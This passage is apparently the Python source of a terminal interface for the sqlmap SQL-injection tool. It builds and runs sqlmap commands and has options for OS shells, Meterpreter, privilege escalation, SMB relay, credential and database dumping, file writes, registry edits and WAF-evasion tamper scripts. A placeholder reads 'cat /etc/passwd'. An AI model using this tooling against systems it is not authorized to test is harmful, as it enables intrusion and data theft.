        yield Input(placeholder="quit=N,follow=N,keep=Y", id="answers-val")
        yield Rule()
        yield Static("OS Shell & Command Execution", classes="sec")
        yield Checkbox("--os-shell  (interactive OS shell via stacked/UDF)", id="opt-os-shell")
        yield Checkbox("--os-pwn  (OOB shell / Meterpreter / VNC)",          id="opt-os-pwn")
        yield Label("OS command  (--os-cmd)  — single command")
        yield Input(placeholder="id; whoami; cat /etc/passwd", id="os-cmd")
        yield Checkbox("--priv-esc  (Linux UDF privilege escalation)",       id="opt-priv-esc")
        yield Checkbox("--os-esc  (Windows privilege escalation)",           id="opt-os-esc")
        yield Checkbox("--os-smbrelay  (Windows SMB relay attack)",          id="opt-smbrelay")
        yield Rule()
        yield Static("UDF Injection", classes="sec")
        yield Checkbox("--udf-inject  (inject custom UDF)", id="opt-udf")
        yield Label("Shared library path  (--shared-lib)")
        yield Input(placeholder="/path/to/udf.so", id="shared-lib")
        yield Rule()
        yield Static("SQL Shell / Queries", classes="sec")
        yield Checkbox("--sql-shell  (interactive SQL prompt)", id="opt-sql-shell")
        yield Label("Direct SQL query  (--sql-query)")
        yield Input(placeholder="SELECT user(),version(),database()", id="sql-query")
        yield Label("SQL statements file  (--sql-file)")
        yield Input(placeholder="/path/to/queries.sql", id="sql-file")
        yield Rule()
        yield Static("Windows Registry", classes="sec")
        yield Checkbox("--reg-read",        id="opt-reg-read")
        yield Checkbox("--reg-add",         id="opt-reg-add")
        yield Checkbox("--reg-del",         id="opt-reg-del")
        yield Label("Registry key  (--reg-key)")
        yield Input(placeholder="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", id="reg-key")
        yield Label("Value name  (--reg-val)")
        yield Input(placeholder="ProductName", id="reg-val")
        yield Label("Value data  (--reg-data)")
        yield Input(placeholder="Windows 10", id="reg-data")
        yield Label("Value type  (--reg-type)")
        yield Input(placeholder="REG_SZ", id="reg-type")
        yield Rule()
        yield Static("Extra / Freeform", classes="sec")
        yield Label("Any additional sqlmap flags")
        yield Input(placeholder="--wizard  --purge  --check-internet", id="extra")

    # ── Event handlers ────────────────────────────────────────────────────────

    def on_mount(self) -> None:
        self.query_one("#url").focus()
        self._update_preview()

    def on_input_changed(self, _)               -> None: self._update_preview()
    def on_select_changed(self, e: Select.Changed) -> None:
        if e.select.id == "waf-preset":
            self._apply_waf_preset(str(e.value) if e.value else "None (manual)")
        self._update_preview()
    def on_checkbox_changed(self, _)             -> None: self._update_preview()

    def on_button_pressed(self, event: Button.Pressed) -> None:
        bid = event.button.id or ""
        if   bid == "btn-start":       self.action_start_scan()
        elif bid == "btn-stop":        self.action_stop_scan()
        elif bid == "btn-clear":       self.action_clear_output()
        elif bid == "btn-save":        self.action_save_profile()
        elif bid == "btn-tamper-all":  self._set_all_tampers(True)
        elif bid == "btn-tamper-none": self._set_all_tampers(False)
        elif bid.startswith("preset-"):
            self._apply_scan_preset(bid[7:].replace("_", " "))
        elif bid.startswith("payload-"):
            label = bid[8:].replace("_"," ").replace("  "," ")
            self._apply_payload_preset(label)
        elif bid.startswith("errstr-"):
            dbms = bid[7:]
            self._apply_error_string(dbms)

    # ── Actions ───────────────────────────────────────────────────────────────

    def action_start_scan(self) -> None:
        if self._running:
            self._status("⚠  Scan already running — Ctrl+X to stop"); return
        if not self._inp("#url") and not self._inp("#urls-file") and not self._inp("#req-file"):
            self._status("⚠  Enter Target URL, URL list, or request file"); return
        cmd = self._build_command()
        log = self.query_one("#output-log", Log)
        self._findings = 0
        self.query_one("#findings-bar", Static).update("Scanning — no findings yet")
        log.write_line(f"\n[bold green]══════ Scan started {datetime.now():%Y-%m-%d %H:%M:%S} ══════[/bold green]")
        log.write_line(f"[dim]CMD:[/dim] {shlex.join(cmd)}\n")
        self._running = True
        self._status("⏳  Scanning…")
        threading.Thread(target=self._run_scan, args=(cmd,), daemon=True).start()

    def action_stop_scan(self) -> None:
        if not self._running:
            self._status("No scan running"); return
        self._running = False
        if self._process:
            try: self._process.terminate()
            except Exception: pass
        self.query_one("#output-log", Log).write_line(
            "\n[bold red]══════ Scan stopped by user ══════[/bold red]\n")
        self._status("■  Stopped")

    def action_clear_output(self) -> None:
        self.query_one("#output-log", Log).clear()
        self.query_one("#findings-bar", Static).update("Output cleared")
        self._findings = 0
        self._status("Cleared")

    def action_save_profile(self) -> None:
        profiles: dict = {}
        if PROFILES_FILE.exists():
            try: profiles = json.loads(PROFILES_FILE.read_text())
            except Exception: pass
        name = f"scan_{datetime.now():%Y%m%d_%H%M%S}"
        profiles[name] = {
            "cmd": shlex.join(self._build_command()),
            "url": self._inp("#url"),
            "tampers": [nm for wid, nm in _ALL_TAMPERS if self._chk(f"#{wid}")],
        }
        PROFILES_FILE.write_text(json.dumps(profiles, indent=2))
        self._status(f"✓  Saved: {name}  →  {PROFILES_FILE}")

    # ── Preset helpers ────────────────────────────────────────────────────────

    def _apply_scan_preset(self, raw: str) -> None:
        name = raw.replace("_", " ").replace("  ", " ").strip()
        # find closest match
        matched = None
        for k in SCAN_PRESETS:
            if k.lower().startswith(name[:4].lower()):
                matched = k; break
        if not matched:
            return
        p = SCAN_PRESETS[matched]
        try:
            if "level"   in p: self.query_one("#level",   Select).value = p["level"]
            if "risk"    in p: self.query_one("#risk",    Select).value = p["risk"]
            if "verbose" in p: self.query_one("#verbose", Select).value = p["verbose"]
            if "threads" in p: self.query_one("#threads", Input).value  = p["threads"]
            if "delay"   in p: self.query_one("#delay",   Input).value  = p["delay"]
            if "crawl"   in p: self.query_one("#crawl-depth", Input).value = p["crawl"]
            for chk, fld in [
                ("batch","opt-batch"),("forms","opt-forms"),
                ("dbs","opt-dbs"),("tables","opt-tables"),
                ("columns","opt-columns"),("users","opt-users"),
                ("passwords","opt-passwords"),("dump","opt-dump"),
                ("dump_all","opt-dump-all"),
            ]:
                if chk in p:
                    self.query_one(f"#{fld}", Checkbox).value = bool(p[chk])
            if "tamper_preset" in p:
                self._apply_waf_preset(p["tamper_preset"])
                self.query_one("#waf-preset", Select).value = p["tamper_preset"]
            # always all techniques
            for t in "BEUSTQ":
                self.query_one(f"#tech-{t}", Checkbox).value = True
        except Exception:
            pass
        self._status(f"Preset applied: {matched}")
        self._update_preview()

    def _apply_waf_preset(self, preset_name: str) -> None:
        tampers = set(WAF_PRESETS.get(preset_name, []))
        for wid, name in _ALL_TAMPERS:
            try: self.query_one(f"#{wid}", Checkbox).value = name in tampers
            except Exception: pass

    def _set_all_tampers(self, state: bool) -> None:
        for wid, _ in _ALL_TAMPERS:
            try: self.query_one(f"#{wid}", Checkbox).value = state
            except Exception: pass
        self._update_preview()

    def _apply_payload_preset(self, label: str) -> None:
        label = label.strip()
        for key, (pre, suf) in PAYLOAD_PRESETS.items():
            if key.lower().replace(" ","") == label.lower().replace(" ","").replace("-","").replace("/",""):
                try:
                    self.query_one("#prefix", Input).value = pre
                    self.query_one("#suffix", Input).value = suf
                    self._status(f"Payload: prefix={pre!r}  suffix={suf!r}")
                except Exception:
                    pass
                return
        self._status(f"Payload preset not matched: {label!r}")

    def _apply_error_string(self, dbms: str) -> None:
        err = ERROR_STRINGS.get(dbms, "")
        if err:
            try:
                self.query_one("#string", Input).value = err
                self._status(f"Error string set for {dbms}")
            except Exception:
                pass

    # ── Command builder ───────────────────────────────────────────────────────

    def _build_command(self) -> list[str]:  # noqa: C901
        cmd = ["sqlmap"]

        # Target
        url = self._inp("#url")
        if url: cmd += ["-u", url]
        uf = self._inp("#urls-file")
        if uf: cmd += ["-m", uf]
        rf = self._inp("#req-file")
        if rf: cmd += ["-r", rf]
        data = self._inp("#data")
        if data: cmd += ["--data", data]
        ct = self._inp("#content-type")
        if ct: cmd += ["--content-type", ct]
        cookie = self._inp("#cookie")
        if cookie: cmd += ["--cookie", cookie]
        ckf = self._inp("#cookie-file")
        if ckf: cmd += ["--load-cookies", ckf]
        if self._chk("#opt-drop-cookie"): cmd.append("--drop-set-cookie")
        hdrs = self._inp("#headers")
        for h in hdrs.split("\\n"):
            h = h.strip()
            if h: cmd += ["--headers", h]
        ref = self._inp("#referer")
        if ref: cmd += ["--referer", ref]
        # UA
        ua = self._sel("#ua-preset")
        if ua == "__random__":
            cmd.append("--random-agent")
        elif ua == "__custom__":
            cua = self._inp("#custom-ua")
            if cua: cmd += ["--user-agent", cua]
        elif ua:
            cmd += ["--user-agent", ua]
        # Header injection points
        if self._chk("#opt-inj-ua"):     cmd += ["-H", "User-Agent: *"]
        if self._chk("#opt-inj-referer"): cmd += ["-H", "Referer: *"]
        if self._chk("#opt-inj-xff"):    cmd += ["-H", "X-Forwarded-For: *"]
        # Auth
        cred = self._inp("#auth-cred")
        if cred: cmd += ["--auth-type", self._sel("#auth-type"), "--auth-cred", cred]
        csrf_tok = self._inp("#csrf-token")
        if csrf_tok: cmd += ["--csrf-token", csrf_tok]
        csrf_url = self._inp("#csrf-url")
        if csrf_url: cmd += ["--csrf-url", csrf_url]
        second = self._inp("#second-url")
        if second: cmd += ["--second-url", second]
        second_req = self._inp("#second-req")
        if second_req: cmd += ["--second-req", second_req]

        # Detect
        tech = "".join(t for t in "BEUSTQ" if self._chk(f"#tech-{t}"))
        if tech and tech != "BEUSTQ": cmd += ["--technique", tech]
        risk = self._sel("#risk")
        if risk and risk != "1": cmd += ["--risk", risk]
        level = self._sel("#level")
        if level and level != "1": cmd += ["--level", level]
        dbms = self._sel("#dbms")
        if dbms: cmd += ["--dbms", dbms]
        dcred = self._inp("#dbms-cred")
        if dcred: cmd += ["--dbms-cred", dcred]
        ts = self._inp("#time-sec")
        if ts and ts != "5": cmd += ["--time-sec", ts]
        uc = self._inp("#union-cols")
        if uc: cmd += ["--union-cols", uc]
        uch = self._inp("#union-char")
        if uch and uch != "NULL": cmd += ["--union-char", uch]
        ufrom = self._inp("#union-from")
        if ufrom: cmd += ["--union-from", ufrom]
        for flag, wid in [("--smart","#opt-smart"),("--parse-errors","#opt-parse-errors"),
                          ("--identify-waf","#opt-id-waf"),("--skip-waf","#opt-skip-waf"),
                          ("--mobile","#opt-mobile"),("--predict-output","#opt-predict"),
                          ("--keep-alive","#opt-keep-alive"),("--null-connection","#opt-null-conn")]:
            if self._chk(wid): cmd.append(flag)
        for flag, wid in [("--string","#string"),("--not-string","#not-string"),
                          ("--regexp","#regexp"),("--code","#code")]:
            v = self._inp(wid)
            if v: cmd += [flag, v]
        if self._chk("#opt-text-only"): cmd.append("--text-only")
        if self._chk("#opt-titles"):    cmd.append("--titles")
        pre = self._inp("#prefix")
        if pre: cmd += ["--prefix", pre]
        suf = self._inp("#suffix")
        if suf: cmd += ["--suffix", suf]
        param = self._inp("#param")
        if param: cmd += ["-p", param]
        skip_p = self._inp("#skip-param")
        if skip_p: cmd += ["--skip", skip_p]
        tf = self._inp("#test-filter")
        if tf: cmd += ["--test-filter", tf]
        tsk = self._inp("#test-skip")
        if tsk: cmd += ["--test-skip", tsk]
        if self._chk("#opt-no-cast-d"): cmd.append("--no-cast")
        if self._chk("#opt-hex-d"):     cmd.append("--hex")

        # WAF — tampers
        selected = [nm for wid, nm in _ALL_TAMPERS if self._chk(f"#{wid}")]
        ct2 = self._inp("#custom-tamper")
        if ct2: selected.append(ct2)
        if selected: cmd += ["--tamper", ",".join(selected)]
        proxy = self._inp("#proxy")
        if proxy: cmd += ["--proxy", proxy]
        pcred = self._inp("#proxy-cred")
        if pcred: cmd += ["--proxy-cred", pcred]
        if self._chk("#opt-tor"):         cmd.append("--tor")
        if self._chk("#opt-check-tor"):   cmd.append("--check-tor")
        delay = self._inp("#delay")
        if delay and delay != "0": cmd += ["--delay", delay]
        tout = self._inp("#timeout")
        if tout and tout != "30": cmd += ["--timeout", tout]
        ret = self._inp("#retries")
        if ret and ret != "3": cmd += ["--retries", ret]
        threads = self._inp("#threads")
        if threads and threads != "1": cmd += ["--threads", threads]
        rand = self._inp("#randomize")
        if rand: cmd += [f"--randomize={rand}"]
        if self._chk("#opt-hpp"):           cmd.append("--hpp")
        if self._chk("#opt-skip-urlencode"):cmd.append("--skip-urlencode")
        if self._chk("#opt-force-ssl"):     cmd.append("--force-ssl")
        if self._chk("#opt-chunked"):       cmd.append("--chunked")
        if self._chk("#opt-put"):           cmd += ["--method", "PUT"]
        safe_url = self._inp("#safe-url")
        if safe_url:
            cmd += ["--safe-url", safe_url]
            sf = self._inp("#safe-freq")
            if sf and sf != "5": cmd += ["--safe-freq", sf]
        dns = self._inp("#dns-domain")
        if dns: cmd += ["--dns-domain", dns]

        # Enum
        for wid, flag in [
            ("#opt-banner","--banner"),("#opt-current-user","--current-user"),
            ("#opt-current-db","--current-db"),("#opt-hostname","--hostname"),
            ("#opt-is-dba","--is-dba"),("#opt-users","--users"),
            ("#opt-passwords","--passwords"),("#opt-privileges","--privileges"),
            ("#opt-roles","--roles"),("#opt-dbs","--dbs"),
            ("#opt-tables","--tables"),("#opt-columns","--columns"),
            ("#opt-schema","--schema"),("#opt-count","--count"),
            ("#opt-dump","--dump"),("#opt-dump-all","--dump-all"),
            ("#opt-search","--search"),("#opt-excl-sys","--exclude-sysdbs"),
            ("#opt-no-cast","--no-cast"),("#opt-no-escape","--no-escape"),
            ("#opt-hex","--hex"),("#opt-fresh","--fresh-queries"),
        ]:
            if self._chk(wid): cmd.append(flag)
        for short, wid in [("-D","#enum-db"),("-T","#enum-table"),
                           ("-C","#enum-col"),("-U","#enum-user")]:
            v = self._inp(wid)
            if v: cmd += [short, v]
        for flag, wid in [("--where","#enum-where"),("--start","#enum-start"),
                          ("--stop","#enum-stop"),("--pivot-column","#enum-pivot")]:
            v = self._inp(wid)
            if v: cmd += [flag, v]
        fr = self._inp("#file-read")
        if fr: cmd += ["--file-read", fr]
        fw, fd = self._inp("#file-write"), self._inp("#file-dest")
        if fw and fd: cmd += ["--file-write", fw, "--file-dest", fd]

        # Advanced
        if self._chk("#opt-batch"):  cmd.append("--batch")
        if self._chk("#opt-forms"):  cmd.append("--forms")
        crawl = self._inp("#crawl-depth")
        if crawl and crawl != "0": cmd += [f"--crawl={crawl}"]
        scope = self._inp("#scope")
        if scope: cmd += ["--scope", scope]
        v_lvl = self._sel("#verbose")
        if v_lvl and v_lvl != "1": cmd += ["-v", v_lvl]
        outdir = self._inp("#output-dir")
        if outdir: cmd += ["--output-dir", outdir]
        if self._chk("#opt-flush"): cmd.append("--flush-session")
        if self._chk("#opt-answers"):
            av = self._inp("#answers-val")
            if av: cmd += ["--answers", av]
        if self._chk("#opt-os-shell"): cmd.append("--os-shell")
        if self._chk("#opt-os-pwn"):   cmd.append("--os-pwn")
        os_cmd = self._inp("#os-cmd")
        if os_cmd: cmd += ["--os-cmd", os_cmd]
        if self._chk("#opt-priv-esc"): cmd.append("--priv-esc")
        if self._chk("#opt-os-esc"):   cmd.append("--os-esc")
        if self._chk("#opt-smbrelay"): cmd.append("--os-smbrelay")
        if self._chk("#opt-udf"):
            cmd.append("--udf-inject")
            sl = self._inp("#shared-lib")
            if sl: cmd += ["--shared-lib", sl]
        if self._chk("#opt-sql-shell"): cmd.append("--sql-shell")
        sql_q = self._inp("#sql-query")
        if sql_q: cmd += ["--sql-query", sql_q]
        sql_f = self._inp("#sql-file")
        if sql_f: cmd += ["--sql-file", sql_f]
        reg_key = self._inp("#reg-key")
        if reg_key:
            if self._chk("#opt-reg-read"): cmd.append("--reg-read")
            if self._chk("#opt-reg-add"):  cmd.append("--reg-add")
            if self._chk("#opt-reg-del"):  cmd.append("--reg-del")
            cmd += ["--reg-key", reg_key]
            for flag, wid in [("--reg-val","#reg-val"),("--reg-data","#reg-data"),
                              ("--reg-type","#reg-type")]:
                v = self._inp(wid)
                if v: cmd += [flag, v]
        extra = self._inp("#extra")
        if extra:
            try: cmd += shlex.split(extra)
            except ValueError: cmd.append(extra)

        return cmd

    # ── Scan runner ───────────────────────────────────────────────────────────

    def _run_scan(self, cmd: list[str]) -> None:
        import shutil
        log = self.query_one("#output-log", Log)
        if not shutil.which("sqlmap"):
            self.call_from_thread(log.write_line,
                "[bold red]ERROR:[/bold red] sqlmap not found — install: pip install sqlmap")
            self._running = False
            self.call_from_thread(self._status, "✗  sqlmap not found")
            return
        try:
            self._process = subprocess.Popen(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1,
            )
            for line in self._process.stdout:
                if not self._running: break
                line = line.rstrip()
                self.call_from_thread(log.write_line, line)
                # track findings
                low = line.lower()
                if any(k in low for k in ["parameter", "injectable", "sqlmap identified",
                                           "is vulnerable", "fetched data"]):
                    self._findings += 1
                    self.call_from_thread(
                        self.query_one("#findings-bar", Static).update,
                        f"[bold green]Findings: {self._findings}[/bold green]  —  {line[:80]}"
                    )
            self._process.wait()
            rc = self._process.returncode
            if self._running:
                msg = (f"[bold green]══════ Scan complete (exit {rc}) {datetime.now():%H:%M:%S} ══════[/bold green]"
                       if rc == 0 else
                       f"[bold yellow]══════ Scan ended (exit {rc}) {datetime.now():%H:%M:%S} ══════[/bold yellow]")
                self.call_from_thread(log.write_line, f"\n{msg}\n")
                self.call_from_thread(self._status,
                    f"✓  Done — exit {rc} — {self._findings} finding(s)")
        except Exception as exc:
            self.call_from_thread(log.write_line, f"[bold red]Error:[/bold red] {exc}")
            self.call_from_thread(self._status, f"✗  {exc}")
        finally:
            self._running = False
            self._process = None

    # ── Helpers ───────────────────────────────────────────────────────────────

    def _inp(self, sel: str) -> str:
        try: return self.query_one(sel, Input).value.strip()
        except Exception: return ""

    def _sel(self, sel: str) -> str:
        try:
            v = self.query_one(sel, Select).value
            return str(v) if v is not None else ""
        except Exception: return ""

    def _chk(self, sel: str) -> bool:
        try: return self.query_one(sel, Checkbox).value
        except Exception: return False

    def _status(self, msg: str) -> None:
        try: self.query_one("#status-bar", Static).update(msg)
        except Exception: pass

    def _update_preview(self) -> None:
        try:
            cmd = self._build_command()
            self.query_one("#cmd-preview", Static).update(f"$ {shlex.join(cmd)}")
        except Exception: pass


if __name__ == "__main__":
    SqlmapTUI().run()
